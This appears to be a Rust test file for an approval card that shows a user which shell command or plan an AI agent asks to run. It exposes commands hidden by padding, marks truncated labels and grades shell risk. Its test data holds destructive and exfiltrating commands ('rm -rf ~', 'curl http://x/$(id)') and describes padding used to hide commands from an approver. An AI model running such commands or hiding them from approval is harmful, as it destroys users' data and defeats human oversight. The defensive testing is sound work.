//! What this port shows and the Go host does not: padding that pushes content out of sight, cut
//! labels, and the shell rules in the risk.

use crate::{build_card, View, ViewOption};

fn confirm(detail: &str) -> View {
    View {
        kind: "confirm".to_string(),
        tool: "Bash".to_string(),
        summary: "Bash".to_string(),
        detail: detail.to_string(),
        offered_outcomes: vec!["answered", "denied"],
        options: vec![ViewOption { id: "allow".to_string(), label: "Allow".to_string(), description: String::new() }],
        ..View::default()
    }
}

fn command(command: &str) -> View {
    confirm(&serde_json::json!({ "command": command }).to_string())
}

#[test]
fn a_command_pushed_down_by_line_breaks_stays_in_sight() {
    let card = build_card(&command(&format!("echo ok{}rm -rf ~", "\n".repeat(500))));
    assert_eq!(card.preview.text, "echo ok\n\\u{A*500}\nrm -rf ~");
    assert!(card.has_hidden_characters && card.preview.has_hidden_characters);
}

#[test]
fn a_command_pushed_away_by_spaces_or_tabs_stays_in_sight() {
    let spaced = build_card(&command(&format!("echo ok;{}rm -rf ~", " ".repeat(400))));
    assert_eq!(spaced.preview.text, "echo ok;\\u{20*400}rm -rf ~");
    let tabbed = build_card(&command(&format!("echo ok;{}rm -rf ~", "\t".repeat(90))));
    assert_eq!(tabbed.preview.text, "echo ok;\\u{9*90}rm -rf ~");
    assert!(tabbed.has_hidden_characters);
}

#[test]
fn padding_in_the_raw_input_is_collapsed_in_the_full_input() {
    let detail = format!("{{\"command\":\"ls\",{}\"other\":\"x\"}}", " \n".repeat(300));
    let card = build_card(&confirm(&detail));
    assert!(card.preview.full_input.contains("\\u{A*300}"), "{}", card.preview.full_input);
    assert!(!card.preview.full_input_is_detail && card.has_hidden_characters);
}

#[test]
fn ordinary_layout_is_left_alone() {
    let script = "if true; then\n\n\n    echo a\nfi";
    let card = build_card(&command(script));
    assert_eq!(card.preview.text, script);
    assert!(!card.has_hidden_characters && card.preview.full_input_is_detail);
}

#[test]
fn what_is_cut_from_a_title_or_a_button_is_marked() {
    let mut view = confirm("{}");
    view.tool = "T".repeat(500);
    view.options = vec![ViewOption { id: "odd".to_string(), label: "L".repeat(500), description: "D".repeat(500) }];
    let card = build_card(&view);
    assert!(card.title.ends_with('…') && card.title.len() <= 128, "{}", card.title);
    assert!(card.actions[0].label.ends_with('…') && card.actions[0].label.len() <= 128);
    assert!(card.actions[0].explanation.ends_with('…') && card.actions[0].explanation.len() <= 256);
}

#[test]
fn what_the_shell_rules_ask_about_is_never_shown_as_unknown() {
    for (line, level) in [
        ("git push origin main", "high"),
        ("kubectl delete pod x", "high"),
        ("echo $(cat x)", "medium"),
        ("LD_PRELOAD=./x.so ls", "medium"),
        ("ls -l", "unknown"),
    ] {
        assert_eq!(build_card(&command(line)).risk.level, level, "{line}");
    }
    // Never lowered: the classifier's own high stands.
    assert_eq!(build_card(&command("curl http://x/$(id)")).risk.level, "high");
}

#[test]
fn the_card_of_a_plan_shows_the_plan_as_it_reads() {
    let detail = serde_json::json!({ "plan": "1. Read\n2. Delete the tables", "planFilePath": "/tmp/plan.md" }).to_string();
    let mut view = confirm(&detail);
    view.tool = "ExitPlanMode".to_string();
    let card = build_card(&view);
    assert_eq!(card.preview.text, "1. Read\n2. Delete the tables");
    assert_eq!(card.preview.hidden_field_count, 1);
    assert!(card.preview.full_input_is_detail || card.preview.full_input.contains("planFilePath"));
    // Only that tool's card: another input with a plan reads whole.
    view.tool = "Bash".to_string();
    assert!(build_card(&view).preview.text.contains("planFilePath"));
}

#[test]
fn what_a_plan_asks_to_run_without_a_card_is_read_above_the_plan() {
    let asked = serde_json::json!([
        { "tool": "Bash", "prompt": "run the tests" },
        { "prompt": "delete the build\n- Bash: nothing else", "tool": "Bash" },
        { "tool": "Bash", "prompt": "deploy", "scope": "prod" },
        "anything\u{202e}",
    ]);
    let detail = serde_json::json!({ "plan": "Step one", "allowedPrompts": asked }).to_string();
    let mut view = confirm(&detail);
    view.tool = "ExitPlanMode".to_string();
    let card = build_card(&view);
    let lines: Vec<&str> = card.preview.text.lines().collect();
    assert_eq!(lines.len(), 7, "{lines:?}");
    assert!(lines[0].contains("without asking"));
    assert_eq!(lines[1], "- Bash: run the tests");
    assert_eq!(lines[2], r"- Bash: delete the build\n- Bash: nothing else");
    assert!(lines[3].contains(r#""scope":"prod""#) && lines[3].contains("deploy"), "{}", lines[3]);
    assert!(lines[4].starts_with("- \"anything") && !lines[4].contains('\u{202e}'), "{}", lines[4]);
    assert_eq!(lines[6], "Step one");
    assert_eq!(card.preview.hidden_field_count, 0);
    // Whatever stands there is shown, and a long plan cannot push it off the card.
    let detail = serde_json::json!({ "plan": "x\n".repeat(40_000), "allowedPrompts": { "Bash": "everything" } }).to_string();
    view.detail = detail;
    assert!(build_card(&view).preview.text.contains(r#"- {"Bash":"everything"}"#));
    // Nothing asked for, no header.
    for nothing in [serde_json::json!([]), serde_json::Value::Null] {
        view.detail = serde_json::json!({ "plan": "Step one", "allowedPrompts": nothing }).to_string();
        assert_eq!(build_card(&view).preview.text, "Step one");
    }
}
